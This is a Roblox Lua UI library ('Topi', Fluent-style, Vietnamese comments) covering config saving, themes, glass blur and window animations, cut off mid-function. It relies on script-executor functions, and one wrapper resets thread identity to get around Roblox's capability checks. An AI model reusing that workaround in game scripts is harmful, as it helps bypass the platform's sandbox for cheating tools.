local TweenService = game:GetService("TweenService")
local UIS = game:GetService("UserInputService")
local RunService = game:GetService("RunService")
local HttpService = game:GetService("HttpService")
local Players = game:GetService("Players")

-- FIX "lacking capability Plugin": khoi phuc quyen thread truoc moi callback
local Safe
do
	local get = getthreadidentity or getidentity or get_thread_identity or getthreadcontext
	local set = setthreadidentity or setidentity or set_thread_identity or setthreadcontext
	local ok, id = pcall(function() return get() end)
	if not ok or type(id) ~= "number" then id = 8 end
	Safe = function(fn)
		if type(fn) ~= "function" then return fn end -- giu nguyen coroutine
		return function(...)
			if set then pcall(set, id) end
			return fn(...)
		end
	end
end
local function On(signal, fn) return signal:Connect(Safe(fn)) end
local rtask = task
local task = setmetatable({
	spawn = function(f, ...) return rtask.spawn(Safe(f), ...) end,
	defer = function(f, ...) return rtask.defer(Safe(f), ...) end,
	delay = function(t, f, ...) return rtask.delay(t, Safe(f), ...) end,
}, { __index = rtask })

local Library = {
	Options = {},
	Unloaded = false,
	UseFluentFont = true,
	FontId = "rbxassetid://12187365364",
	NoiseId = "rbxassetid://9968344227",
	FlowDuration = 0.4,
	GlassDistance = 0.001, -- khoang cach tam kinh toi camera (blur that)
	TierId = 3, AnimOff = false, AnimScale = 1, FX = true, BlurOn = true,
}

local Connections = {}
local Registry = {} -- dung cho o tim kiem
local function Connect(signal, fn)
	local c = On(signal, fn)
	table.insert(Connections, c)
	return c
end

local function SafeDestroy(inst)
	if not inst then return end
	pcall(function()
		if typeof(inst) == "Instance" then
			inst:Destroy()
		elseif type(inst) == "table" and type(inst.Destroy) == "function" then
			inst:Destroy()
		end
	end)
end

----------------------------------------------------------------------
-- Config (save / load) - file: Topi/<TenNguoiChoi>-Topi.json
----------------------------------------------------------------------
Library.ConfigFolder = "Topi"
Library.ConfigSuffix = "-Topi.json"
Library.AutoSave = true
Library.Settings = {}
local SavePending = false

local function HasFS()
	return type(writefile) == "function" and type(readfile) == "function"
		and type(isfolder) == "function" and type(makefolder) == "function"
end

function Library:GetConfigPath()
	local name = "Player"
	pcall(function() name = Players.LocalPlayer.Name end)
	return self.ConfigFolder .. "/" .. name .. self.ConfigSuffix
end

-- Doc file config vao Library.Settings (khong dong vao UI, dung de lay gia tri mac dinh luc tao element)
function Library:LoadConfig()
	if not HasFS() then return self.Settings end
	local ok, data = pcall(function()
		local path = self:GetConfigPath()
		if type(isfile) == "function" and not isfile(path) then return nil end
		return HttpService:JSONDecode(readfile(path))
	end)
	if ok and type(data) == "table" then
		self.Settings = data
	end
	return self.Settings
end

-- Ghi toan bo gia tri hien tai cua cac option ra file
function Library:SaveConfig()
	SavePending = false
	if not HasFS() then return false end
	local data = {}
	for k, v in pairs(self.Settings) do data[tostring(k)] = v end
	for idx, o in pairs(self.Options) do
		if o.Value ~= nil then
			if o.Type == "Dropdown" and o.Multi then
				local list = {}
				local src = (o.ClickOrder and o.Order) or o.Values
				for _, v in ipairs(src) do
					if o.Value[v] then table.insert(list, v) end
				end
				data[tostring(idx)] = list
			else
				data[tostring(idx)] = o.Value
			end
		end
	end
	self.Settings = data
	local ok = pcall(function()
		if not isfolder(self.ConfigFolder) then makefolder(self.ConfigFolder) end
		writefile(self:GetConfigPath(), HttpService:JSONEncode(data))
	end)
	return ok
end

-- Doc lai file va ap len cac option dang co (kich callback)
function Library:ApplyConfig()
	self:LoadConfig()
	for idx, o in pairs(self.Options) do
		local v = self.Settings[tostring(idx)]
		if v ~= nil and o.SetValue then
			pcall(function()
				if o.Type == "Slider" then o:SetValue(v, false, true) else o:SetValue(v) end
			end)
		end
	end
end

function Library:DeleteConfig()
	self.Settings = {}
	if HasFS() and type(isfile) == "function" and type(delfile) == "function" then
		pcall(function()
			local path = self:GetConfigPath()
			if isfile(path) then delfile(path) end
		end)
	end
end

-- Gom nhieu thay doi lien tiep thanh 1 lan ghi file
function Library:_QueueSave()
	if SavePending or self.Unloaded or not self.AutoSave then return end
	SavePending = true
	task.delay(0.6, function()
		if SavePending and not Library.Unloaded then Library:SaveConfig() end
	end)
end

local function ConfigValue(idx)
	return Library.Settings[tostring(idx)]
end

Library:LoadConfig()

----------------------------------------------------------------------
-- Theme (Fluent Dark) - giu nguyen mau goc
----------------------------------------------------------------------
local Theme = {
	Accent = Color3.fromRGB(96, 205, 255),
	AcrylicBorder = Color3.fromRGB(90, 90, 90),
	GradientA = Color3.fromRGB(60, 60, 60),
	GradientB = Color3.fromRGB(40, 40, 40),
	TitleBarLine = Color3.fromRGB(75, 75, 75),
	Text = Color3.fromRGB(240, 240, 240),
	SubText = Color3.fromRGB(170, 170, 170),
	Element = Color3.fromRGB(120, 120, 120),
	ElementBorder = Color3.fromRGB(35, 35, 35),
	InElementBorder = Color3.fromRGB(90, 90, 90),
	ToggleOff = Color3.fromRGB(175, 175, 175),
	ToggleOn = Color3.fromRGB(0, 0, 0),
	ToggleStroke = Color3.fromRGB(167, 167, 167),
	SliderRail = Color3.fromRGB(120, 120, 120),
	Input = Color3.fromRGB(160, 160, 160),
	InputFocused = Color3.fromRGB(10, 10, 10),
	InputIndicator = Color3.fromRGB(150, 150, 150),
	DropdownHolder = Color3.fromRGB(45, 45, 45),
	DropdownBorder = Color3.fromRGB(35, 35, 35),
	ToggleOnLiquid = Color3.fromRGB(52, 199, 89),   -- bat = xanh
	ToggleOffLiquid = Color3.fromRGB(228, 228, 234), -- tat = trang
}

----------------------------------------------------------------------
-- Helpers
----------------------------------------------------------------------
local FontCache = {}
local function GetFont(weight)
	weight = weight or Enum.FontWeight.Regular
	if not FontCache[weight] then
		local f
		if Library.UseFluentFont then
			local ok, res = pcall(Font.new, Library.FontId, weight, Enum.FontStyle.Normal)
			if ok then f = res end
		end
		FontCache[weight] = f or Font.fromEnum(Enum.Font.GothamMedium)
	end
	return FontCache[weight]
end

local function Create(class, props, children)
	local inst = Instance.new(class)
	local parent
	for k, v in pairs(props or {}) do
		if k == "Parent" then parent = v else inst[k] = v end
	end
	for _, c in ipairs(children or {}) do c.Parent = inst end
	if parent then inst.Parent = parent end
	return inst
end

local function Corner(r) return Create("UICorner", { CornerRadius = UDim.new(0, r) }) end
local function Round() return Create("UICorner", { CornerRadius = UDim.new(1, 0) }) end
local function Stroke(color, thickness, transparency)
	return Create("UIStroke", {
		Color = color, Thickness = thickness or 1, Transparency = transparency or 0,
		ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
	})
end

-- Tween "thong minh" theo cap do hoa:
--   AnimOff (do hoa thap nhat) = gan thang gia tri, KHONG co hoat anh nao
--   AnimScale = he so thoi gian cua moi hoat anh theo cap do hoa
local function FakeTween(inst, props)
	local o = { PlaybackState = Enum.PlaybackState.Completed }
	function o:Play()
		for k, v in pairs(props) do
			pcall(function() inst[k] = v end)
		end
	end
	function o:Cancel() end
	function o:Pause() end
	o.Completed = {
		Connect = function(_, fn)
			task.defer(fn, Enum.PlaybackState.Completed)
			return { Disconnect = function() end, Connected = false }
		end,
		Wait = function() return Enum.PlaybackState.Completed end,
	}
	return o
end

local function NewTween(inst, info, props)
	if Library.AnimOff then return FakeTween(inst, props) end
	local sc = Library.AnimScale or 1
	if sc ~= 1 then
		info = TweenInfo.new(info.Time * sc, info.EasingStyle, info.EasingDirection, info.RepeatCount, info.Reverses, info.DelayTime * sc)
	end
	return TweenService:Create(inst, info, props)
end

local function Tween(inst, t, props)
	local tw = NewTween(inst, TweenInfo.new(t, Enum.EasingStyle.Quint, Enum.EasingDirection.Out), props)
	tw:Play()
	return tw
end

-- Tween voi style tuy chon (dung cho hieu ung "nay / dan hoi" kieu kinh long)
local function TweenS(inst, t, style, dir, props)
	local tw = NewTween(inst, TweenInfo.new(t, style, dir), props)
	tw:Play()
	return tw
end

-- delay cho hoat anh: tat animation thi chay ngay
local function Delay(t, fn)
	if Library.AnimOff then return task.defer(fn) end
	return task.delay(t * (Library.AnimScale or 1), fn)
end

local function NewLabel(parent, text, size, weight, color, transparency, extra)
	local props = {
		Parent = parent, BackgroundTransparency = 1, BorderSizePixel = 0,
		Text = text or "", TextSize = size or 13, FontFace = GetFont(weight),
		TextColor3 = color or Theme.Text, TextTransparency = transparency or 0,
		TextXAlignment = Enum.TextXAlignment.Left, TextYAlignment = Enum.TextYAlignment.Center,
		TextWrapped = true, AutomaticSize = Enum.AutomaticSize.Y, Size = UDim2.new(1, 0, 0, 0),
	}
	for k, v in pairs(extra or {}) do props[k] = v end
	return Create("TextLabel", props)
end

local function DrawX(parent, len, color)
	for _, rot in ipairs({ 45, -45 }) do
		Create("Frame", {
			Parent = parent, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(0.5, 0.5),
			Size = UDim2.fromOffset(len, 1), Rotation = rot, BackgroundColor3 = color or Theme.Text, BorderSizePixel = 0,
		})
	end
end

local function DrawMaximize(parent, size, color)
	Create("Frame", {
		Parent = parent, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(0.5, 0.5),
		Size = UDim2.fromOffset(size, size), BackgroundTransparency = 1, BorderSizePixel = 0,
	}, { Stroke(color or Theme.Text, 1.5, 0) })
end

local function DrawRestore(parent, size, color)
	Create("Frame", {
		Parent = parent, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.new(0.5, 2, 0.5, -2),
		Size = UDim2.fromOffset(size, size), BackgroundTransparency = 1, BorderSizePixel = 0,
	}, { Stroke(color or Theme.Text, 1.5, 0.5) })
	Create("Frame", {
		Parent = parent, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.new(0.5, -2, 0.5, 2),
		Size = UDim2.fromOffset(size, size), BackgroundTransparency = 1, BorderSizePixel = 0, ZIndex = 2,
	}, { Stroke(color or Theme.Text, 1.5, 0) })
end

local function DrawSearch(parent, color)
	Create("Frame", {
		Parent = parent, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.new(0.5, -1.5, 0.5, -1.5),
		Size = UDim2.fromOffset(10, 10), BackgroundTransparency = 1, BorderSizePixel = 0,
	}, { Round(), Stroke(color or Theme.Text, 1.5, 0) })
	Create("Frame", {
		Parent = parent, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.new(0.5, 4.5, 0.5, 4.5),
		Size = UDim2.fromOffset(6, 1.5), Rotation = 45, BackgroundColor3 = color or Theme.Text, BorderSizePixel = 0,
	})
end

local function GetGuiParent()
	local ok, h = pcall(function() return gethui and gethui() end)
	if ok and h then return h end
	local ok2 = pcall(function() return game:GetService("CoreGui"):GetChildren() end)
	if ok2 then return game:GetService("CoreGui") end
	return Players.LocalPlayer:WaitForChild("PlayerGui")
end

-- Chay lai script: xoa UI cu truoc khi tao UI moi
do
	local env = (type(getgenv) == "function" and getgenv()) or _G
	local old = env.__TopiUI_Instance
	if type(old) == "table" and old ~= Library and type(old._FinalUnload) == "function" then
		pcall(function() old:_FinalUnload() end)
	end
	-- quet them GUI con sot (ban lib cu chua co registry / unload loi)
	pcall(function()
		for _, g in ipairs(GetGuiParent():GetChildren()) do
			if g:IsA("ScreenGui") and g.Name:sub(1, 7) == "TopiUI_" then g:Destroy() end
		end
	end)
	env.__TopiUI_Instance = Library
end

local Gui
local function GetGui()
	if Gui and Gui.Parent then return Gui end
	Gui = Create("ScreenGui", {
		Name = "TopiUI_" .. HttpService:GenerateGUID(false):sub(1, 8),
		ResetOnSpawn = false, IgnoreGuiInset = true,
		ZIndexBehavior = Enum.ZIndexBehavior.Sibling, DisplayOrder = 999,
	})
	Gui.Parent = GetGuiParent()
	return Gui
end

----------------------------------------------------------------------
-- Do hoa: tu doc setting do hoa cua nguoi choi -> chinh liquid glass + animation
--   Level 1 (thap nhat) : TAT HAN liquid glass + moi hoat anh
--   Level 2-3 (Low)     : kinh mo don gian (khong blur that), hoat anh nhanh / gon
--   Level 4-6 (Medium)  : blur that + hoat anh day du
--   Level 7-10 (High)   : blur that + do bong kinh + hieu ung day du
-- Library.QualityOverride = 1..10 de ep cap do hoa (nil = tu dong theo setting)
----------------------------------------------------------------------
Library.QualityOverride = nil
Library.Level = 10
Library.GlassParams = {
	[1] = { name = "Low", bgT = 0.40, noiseT = 0.94, rimT = 0.55, sheenT = 0.93, dof = 0, anim = 0.6 },
	[2] = { name = "Medium", bgT = 0.52, noiseT = 0.92, rimT = 0.35, sheenT = 0.89, dof = 0.8, anim = 0.85 },
	[3] = { name = "High", bgT = 0.58, noiseT = 0.90, rimT = 0.20, sheenT = 0.85, dof = 1, anim = 1 },
}
Library._Appliers = {}

local function ReadGraphicsLevel()
	if type(Library.QualityOverride) == "number" then
		return math.clamp(math.floor(Library.QualityOverride), 1, 10)
	end
	local lvl
	pcall(function()
		local saved = UserSettings():GetService("UserGameSettings").SavedQualityLevel
		if saved and saved.Value > 0 then lvl = saved.Value end
	end)
	if not lvl then
		pcall(function()
			local q = settings().Rendering.QualityLevel
			if q and q.Value > 0 then lvl = math.clamp(math.ceil(q.Value / 2.1), 1, 10) end
		end)
	end
	return lvl or 5
end

local function TierOf(lv)
	if lv <= 1 then return 0 end
	if lv <= 3 then return 1 end
	if lv <= 6 then return 2 end
	return 3
end

function Library:_ApplyTier()
	local t = TierOf(self.Level)
	self.TierId = t
	self.AnimOff = (t == 0)
	self.BlurOn = (t >= 2)
	self.FX = (t >= 2)
	self.AnimScale = (t >= 1) and self.GlassParams[t].anim or 1
	for _, fn in ipairs(self._Appliers) do pcall(fn) end
	if self._GlassRefresh then pcall(self._GlassRefresh) end
end

function Library:_CheckQuality()
	local lv = ReadGraphicsLevel()
	if lv ~= self.Level or not self._tierReady then
		self.Level = lv
		self._tierReady = true
		self:_ApplyTier()
	end
end

function Library:GetGraphics()
	return self.Level, (self.TierId == 0 and "Off") or self.GlassParams[self.TierId].name
end

function Library:SetQualityOverride(n)
	self.QualityOverride = n
	self:_CheckQuality()
end

local function NotifyColor()
	if Library.TierId == 0 then return Color3.fromRGB(45, 45, 45) end
	return Color3.fromRGB(34, 34, 40)
end
local function NotifyTransp()
	if Library.TierId == 0 then return 0.25 end
	return math.clamp(Library.GlassParams[Library.TierId].bgT - 0.12, 0.25, 0.8)
end

-- Blur that sau kinh: tam kinh (Part Glass) dat sat camera + DepthOfField (cung cach Fluent Acrylic).
-- Chi chay khi do hoa >= Medium.
local Glass = { List = {}, Running = false, DofOn = false }
local DOFSaved = {}

local function SetDOF(on)
	if on == Glass.DofOn then return end
	Glass.DofOn = on
	pcall(function()
		local Lighting = game:GetService("Lighting")
		if on then
			DOFSaved = {}
			local function reg(o)
				if o:IsA("DepthOfFieldEffect") and o ~= Glass.DOF then
					DOFSaved[o] = o.Enabled
					o.Enabled = false
				end
			end
			for _, c in ipairs(Lighting:GetChildren()) do reg(c) end
			local cam = workspace.CurrentCamera
			if cam then
				for _, c in ipairs(cam:GetChildren()) do reg(c) end
			end
			if not Glass.DOF or not Glass.DOF.Parent then
				local e = Instance.new("DepthOfFieldEffect")
				e.Name = "TopiGlassDOF"
				e.FarIntensity = 0
				e.InFocusRadius = 0.1
				e.NearIntensity = (Library.GlassParams[Library.TierId] or Library.GlassParams[3]).dof
				e.Parent = Lighting
				Glass.DOF = e
			end
			Glass.DOF.Enabled = true
		else
			SafeDestroy(Glass.DOF)
			Glass.DOF = nil
			for o, en in pairs(DOFSaved) do
				pcall(function() o.Enabled = en end)
			end
			DOFSaved = {}
		end
	end)
end

local function GlassPartNew(kind)
	local p = Instance.new("Part")
	p.Name = "TopiGlass"
	-- SmoothPlastic cho Part nen (khong phai "lens") de khong con ve sang choi/phan chieu tren nen mo.
	p.Material = (kind == "lens") and Enum.Material.Glass or Enum.Material.SmoothPlastic
	p.Size = Vector3.new(1, 1, 0)
	p.Anchored = true
	p.CanCollide = false
	p.Locked = true
	p.CastShadow = false
	pcall(function()
		p.CanTouch = false
		p.CanQuery = false
	end)
	local m = Instance.new("SpecialMesh")
	m.Offset = Vector3.new(0, 0, -0.000001)
	if kind == "lens" then
		-- thau kinh loi (elipsoid det): khuc xa / bop meo vat the 3D phia sau
		-- Transparency = 1 de khong con hien vien trang/sang o rim cua Part Glass (theo yeu cau).
		p.Color = Color3.new(1, 1, 1)
		p.Transparency = 1
		m.MeshType = Enum.MeshType.Sphere
	else
		p.Color = Color3.new(0, 0, 0)
		p.Transparency = 0.98
		m.MeshType = Enum.MeshType.Brick
	end
	m.Parent = p
	return { Part = p, Mesh = m, Kind = kind }
end

local function GlassShown(g)
	local p = g
	while p and not p:IsA("LayerCollector") do
		if p:IsA("GuiObject") and not p.Visible then return false end
		p = p.Parent
	end
	return p ~= nil and (not p:IsA("ScreenGui") or p.Enabled)
end

local function GlassPlace(pe, cam, x, y, w, h)
	local cf = cam.CFrame
	local look = cf.LookVector
	local D = Library.GlassDistance
	local function pt(px, py)
		local r = cam:ViewportPointToRay(px, py)
		local d = r.Direction
		return r.Origin + d * (D / d:Dot(look))
	end
	local tl, tr, bl, br = pt(x, y), pt(x + w, y), pt(x, y + h), pt(x + w, y + h)
	local width, height = (tr - tl).Magnitude, (bl - tl).Magnitude
	pe.Part.CFrame = CFrame.fromMatrix((tl + br) / 2, cf.XVector, cf.YVector, cf.ZVector)
	local z = 0
	if pe.Kind == "lens" then
		-- do day thau kinh ~ nua canh ngan (Part.Size.Z toi thieu 0.001)
		z = math.min(width, height) * 0.5 / 0.001
	end
	pe.Mesh.Scale = Vector3.new(width, height, z)
end

local function GlassStep()
	local cam = workspace.CurrentCamera
	if not cam then return end
	if not Glass.Folder or Glass.Folder.Parent ~= cam then
		SafeDestroy(Glass.Folder)
		Glass.Folder = Instance.new("Folder")
		Glass.Folder.Name = "TopiGlassFolder"
		Glass.Folder.Parent = cam
		for _, it in ipairs(Glass.List) do it.Pool = {} end
	end
	local any = false
	for idx = #Glass.List, 1, -1 do
		local it = Glass.List[idx]
		local g = it.Gui
		if not g.Parent then
			-- GUI da bi huy: don dep
			for _, pe in ipairs(it.Pool) do SafeDestroy(pe.Part) end
			table.remove(Glass.List, idx)
		else
			local rects = {}
			if GlassShown(g) and (not it.Alpha or it.Alpha() > 0.35) and (not it.On or it.On()) then
				local ap, as = g.AbsolutePosition, g.AbsoluteSize
				if as.X > 2 and as.Y > 2 then
					if it.Rects then
						rects = it.Rects(ap, as) or {}
					else
						local r = it.Radius and it.Radius() or 0
						r = math.min(r, as.X / 2, as.Y / 2)
						if r >= 3 then
							-- hinh chu thap: bo 4 goc de blur khong lo ra ngoai goc bo tron
							if as.Y - 2 * r > 0.5 then rects[#rects + 1] = { ap.X, ap.Y + r, as.X, as.Y - 2 * r } end
							if as.X - 2 * r > 0.5 then rects[#rects + 1] = { ap.X + r, ap.Y, as.X - 2 * r, as.Y } end
						else
							rects[1] = { ap.X, ap.Y, as.X, as.Y }
						end
					end
				end
			end
			for i = 1, math.max(#rects, #it.Pool) do
				local rc, pe = rects[i], it.Pool[i]
				if rc and rc[3] > 0.5 and rc[4] > 0.5 then
					if not pe then
						pe = GlassPartNew(it.Kind)
						it.Pool[i] = pe
					end
					if pe.Part.Parent ~= Glass.Folder then pe.Part.Parent = Glass.Folder end
					GlassPlace(pe, cam, rc[1], rc[2], rc[3], rc[4])
					any = true
				elseif pe and pe.Part.Parent then
					pe.Part.Parent = nil
				end
			end
		end
	end
	SetDOF(any)
end

local function GlassClearParts()
	for _, it in ipairs(Glass.List) do
		for _, pe in ipairs(it.Pool) do SafeDestroy(pe.Part) end
		it.Pool = {}
	end
	SafeDestroy(Glass.Folder)
	Glass.Folder = nil
end

function Glass.Refresh()
	local want = Library.BlurOn and #Glass.List > 0 and not Library.Unloaded
	if want and not Glass.Running then
		Glass.Running = true
		Glass.Conn = On(RunService.RenderStepped, function() pcall(GlassStep) end)
	elseif not want and Glass.Running then
		Glass.Running = false
		if Glass.Conn then Glass.Conn:Disconnect() end
		Glass.Conn = nil
		GlassClearParts()
		SetDOF(false)
	end
	local p = Library.GlassParams[Library.TierId]
	if Glass.DOF and p then Glass.DOF.NearIntensity = p.dof end
end
Library._GlassRefresh = Glass.Refresh

-- opts.Radius (function -> pixel, da nhan UIScale), opts.Alpha (function -> 0..1)
function Library:_GlassRegister(gui, opts)
	-- Da tat han Part 3D lam nen mo phia sau (theo yeu cau) vi no bi lech so voi GUI 2D
	-- va gay vet sang/hinh chu nhat trang ma. Khong tao Part, khong them vao Glass.List.
	return {}
end

function Library:_GlassUnregister(it)
	if type(it) ~= "table" then return end
	for i, x in ipairs(Glass.List or {}) do
		if x == it then
			table.remove(Glass.List, i)
			break
		end
	end
	for _, pe in ipairs(it.Pool or {}) do SafeDestroy(pe.Part) end
	it.Pool = {}
	pcall(Glass.Refresh)
end

Library._GlassDestroy = function()
	GlassClearParts()
	Glass.List = {}
	Glass.Refresh()
	SetDOF(false)
end

local GuiService = game:GetService("GuiService")

-- Toa do con tro trong khong gian ScreenGui (IgnoreGuiInset = true)
local function PointerGui(i)
	local inset = GuiService:GetGuiInset()
	return Vector2.new(i.Position.X + inset.X, i.Position.Y + inset.Y)
end

local function IsPress(i)
	return i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch
end

-- Thau kinh "song": vat the 3D phia sau UI bi bop meo (Part Glass dang elipsoid) khi dang tuong tac.
-- opts.On (function -> bool) bat/tat, opts.Rects (function(ap, as) -> list {x,y,w,h}) neu khong muon dung ca khung.
function Library:_LensRegister(gui, opts)
	opts = opts or {}
	local it = { Gui = gui, Kind = "lens", Radius = opts.Radius, Alpha = opts.Alpha, On = opts.On, Rects = opts.Rects, Pool = {} }
	table.insert(Glass.List, it)
	Glass.Refresh()
	return it
end

local LENS_COLORS = ColorSequence.new({
	ColorSequenceKeypoint.new(0, Color3.fromRGB(255, 140, 220)),
	ColorSequenceKeypoint.new(0.3, Color3.new(1, 1, 1)),
	ColorSequenceKeypoint.new(0.55, Color3.fromRGB(130, 255, 190)),
	ColorSequenceKeypoint.new(0.8, Color3.new(1, 1, 1)),
	ColorSequenceKeypoint.new(1, Color3.fromRGB(255, 140, 220)),
})

-- Hieu ung "cham vao kinh": vien sang co sac cau vong (tim/xanh) + loi sang giua. ctl:Set(0..1)
-- Do hoa thap nhat: khong lam gi.
local function LensFX(frame, corner)
	corner = corner or UDim.new(1, 0)
	-- Da bo LensGlow (khoi nen trang phat sang giua khi tuong tac). Chi giu LensFringe: vien cau vong.
	local fringe = Create("Frame", {
		Name = "LensFringe", Parent = frame, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(0.5, 0.5),
		Size = UDim2.new(1, -3, 1, -3), BackgroundTransparency = 1, BorderSizePixel = 0,
	}, { Create("UICorner", { CornerRadius = corner }) })
	local st = Create("UIStroke", { Parent = fringe, Color = Color3.new(1, 1, 1), Thickness = 1, Transparency = 1 })
	Create("UIGradient", { Parent = st, Color = LENS_COLORS, Rotation = 30 })
	local ctl = {}
	function ctl:Set(a, instant)
		if Library.TierId == 0 then a = 0 end
		local p2 = { Transparency = 1 - 0.85 * a, Thickness = 1 + a }
		if instant then
			st.Transparency, st.Thickness = p2.Transparency, p2.Thickness
		else
			Tween(st, 0.25, p2)
		end
	end
	return ctl
end

-- tu theo doi setting do hoa (doi trong luc dang chay cung duoc)
pcall(function()
	Connect(UserSettings():GetService("UserGameSettings"):GetPropertyChangedSignal("SavedQualityLevel"), function()
		Library:_CheckQuality()
	end)
end)
pcall(function()
	Connect(settings().Rendering:GetPropertyChangedSignal("QualityLevel"), function()
		Library:_CheckQuality()
	end)
end)
task.spawn(function()
	while not Library.Unloaded do
		task.wait(1)
		if Library.Unloaded then break end
		Library:_CheckQuality()
	end
end)
Library:_CheckQuality()

----------------------------------------------------------------------
-- Flow animation (UI <-> nut toggle, kieu giot nuoc hut vao / nha ra)
----------------------------------------------------------------------
local FlowAnim = {}
FlowAnim.__index = FlowAnim

-- Giot nuoc nho bay giua UI va toggle
local function Droplet(from, to, delay, dur, size, onArrive, fadeOut)
	if not Library.FX then return end
	task.delay(delay, function()
		if Library.Unloaded then return end
		local gui = GetGui()
		local d = Create("Frame", {
			Parent = gui, AnchorPoint = Vector2.new(0.5, 0.5),
			Position = UDim2.fromOffset(from.X, from.Y), Size = UDim2.fromOffset(2, 2),
			BackgroundColor3 = Color3.new(1, 1, 1), BackgroundTransparency = 1, BorderSizePixel = 0, ZIndex = 140,
		}, { Round(), Stroke(Theme.Accent, 1.5, 1) })
		local st = d:FindFirstChildOfClass("UIStroke")
		TweenS(d, 0.14, Enum.EasingStyle.Back, Enum.EasingDirection.Out, {
			Size = UDim2.fromOffset(size, size), BackgroundTransparency = 0.7,
		})
		TweenS(st, 0.14, Enum.EasingStyle.Quad, Enum.EasingDirection.Out, { Transparency = 0.2 })
		task.delay(0.1, function()
			if not d.Parent then return end
			local goal = { Position = UDim2.fromOffset(to.X, to.Y) }
			if not fadeOut then goal.Size = UDim2.fromOffset(4, 4) end
			local t = TweenS(d, dur, Enum.EasingStyle.Quad, Enum.EasingDirection.InOut, goal)
			On(t.Completed, function()
				if fadeOut and d.Parent then
					TweenS(d, 0.2, Enum.EasingStyle.Quad, Enum.EasingDirection.Out, { BackgroundTransparency = 1 })
					TweenS(st, 0.2, Enum.EasingStyle.Quad, Enum.EasingDirection.Out, { Transparency = 1 })
					task.delay(0.22, function() SafeDestroy(d) end)
				else
					SafeDestroy(d)
				end
				if onArrive then onArrive() end
			end)
		end)
	end)
end

function FlowAnim.new(window, toggleInst, toggleScale)
	return setmetatable({
		Window = window,
		Toggle = toggleInst,
		Scale = toggleScale,
		Playing = false, -- chi mang tinh thong tin: dang co animation chay (KHONG chan an/hien nua)
		Locked = false,  -- chi dung cho intro: khoa an/hien trong luc intro chay
		_tok = 0,        -- token: moi lan Hide/Show moi se vo hieu hoa animation cu
		_tw = {},        -- cac tween cua Hide/Show dang chay
		_full = true,    -- true = Main dang o size/pos tu nhien (chua bi thu nho ve toggle)
	}, FlowAnim)
end

-- Huy animation Hide/Show dang chay (tween dung tai cho, callback cu bi bo qua)
function FlowAnim:_Cancel()
	self._tok = self._tok + 1
	for _, t in ipairs(self._tw) do
		pcall(function() t:Cancel() end)
	end
	table.clear(self._tw)
	return self._tok
end

function FlowAnim:_Play(inst, info, props)
	local t = NewTween(inst, info, props)
	table.insert(self._tw, t)
	t:Play()
	return t
end

function FlowAnim:_TogglePos()
	local gui = GetGui()
	local tp = self.Toggle.AbsolutePosition
	local ts = self.Toggle.AbsoluteSize
	local gp = gui.AbsolutePosition
	return Vector2.new(tp.X + ts.X / 2 - gp.X, tp.Y + ts.Y / 2 - gp.Y), ts
end

-- Toggle phong len roi nay lai (giot nuoc nhap vao)
function FlowAnim:_Pulse(amount)
	if Library.AnimOff then return end
	local s = self.Scale
	if not s or not s.Parent then return end
	TweenS(s, 0.12, Enum.EasingStyle.Quad, Enum.EasingDirection.Out, { Scale = amount })
	task.delay(0.12, function()
		if s.Parent then
			TweenS(s, 0.45, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Scale = 1 })
		end
	end)
end

-- Vong song lan ra tu toggle
function FlowAnim:_Ripple()
	if not Library.FX then return end
	-- [VA 2] khong tao GUI moi sau khi Unload
	if Library.Unloaded then return end
	local gui = GetGui()
	local c, ts = self:_TogglePos()
	local r = Create("Frame", {
		Parent = gui, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromOffset(c.X, c.Y),
		Size = UDim2.fromOffset(ts.X, ts.X), BackgroundTransparency = 1, BorderSizePixel = 0, ZIndex = 99,
	}, { Round(), Stroke(Theme.Accent, 2, 0.1) })
	TweenS(r, 0.55, Enum.EasingStyle.Quint, Enum.EasingDirection.Out, { Size = UDim2.fromOffset(ts.X * 1.9, ts.X * 1.9) })
	TweenS(r:FindFirstChildOfClass("UIStroke"), 0.55, Enum.EasingStyle.Quad, Enum.EasingDirection.Out, { Transparency = 1 })
	task.delay(0.6, function() SafeDestroy(r) end)
end

function FlowAnim:Hide(onDone)
	if Library.AnimOff then
		local W = self.Window
		local main = W.Main
		if not main.Parent then return end
		self:_Cancel()
		if not self._full and W._hideSize then
			main.Size, main.Position = W._hideSize, W._hidePos
			W._corner.CornerRadius = UDim.new(0, 8)
		end
		main.Visible = false
		self._full = true
		self.Playing = false
		if onDone then task.defer(onDone) end
		return
	end
	local W = self.Window
	local main = W.Main
	if not main.Parent then return end

	-- nhan lien tuc van duoc: huy animation dang chay, bat dau ngay tu trang thai hien tai
	local tok = self:_Cancel()
	self.Playing = true

	local gui = GetGui()
	-- chi luu size/pos goc khi Main dang o trang thai tu nhien (khong luu gia tri giua chung animation)
	if self._full then
		W._hideSize, W._hidePos = main.Size, main.Position
		self._full = false
	end

	local ms = main.AbsoluteSize
	local mp = main.AbsolutePosition - gui.AbsolutePosition
	local tc, ts = self:_TogglePos()
	local d = math.min(ts.X, ts.Y)
	local sc = W._uiScale and W._uiScale.Scale or 1
	local dur = Library.FlowDuration + 0.15

	-- cac giot nuoc bay vao toggle
	for i = 1, 3 do
		local from = Vector2.new(mp.X + ms.X * (0.2 + 0.6 * math.random()), mp.Y + ms.Y * (0.2 + 0.6 * math.random()))
		Droplet(from, tc, (i - 1) * 0.07, 0.42, math.random(14, 22), function() self:_Pulse(1.12) end, false)
	end

	task.delay(0.12, function()
		if tok ~= self._tok then return end -- da co lan an/hien moi de len
		if Library.Unloaded or not main.Parent then
			self.Playing = false
			if onDone then onDone() end
			return
		end
		local info = TweenInfo.new(dur, Enum.EasingStyle.Back, Enum.EasingDirection.In)
		local t = self:_Play(main, info, {
			Size = UDim2.fromOffset(d / sc, d / sc),
			Position = UDim2.fromOffset(tc.X, tc.Y),
		})
		self:_Play(W._corner, info, { CornerRadius = UDim.new(0, d / 2 / sc) })
		self:_Play(main, TweenInfo.new(dur * 0.85, Enum.EasingStyle.Quad, Enum.EasingDirection.In), {
			GroupTransparency = 1,
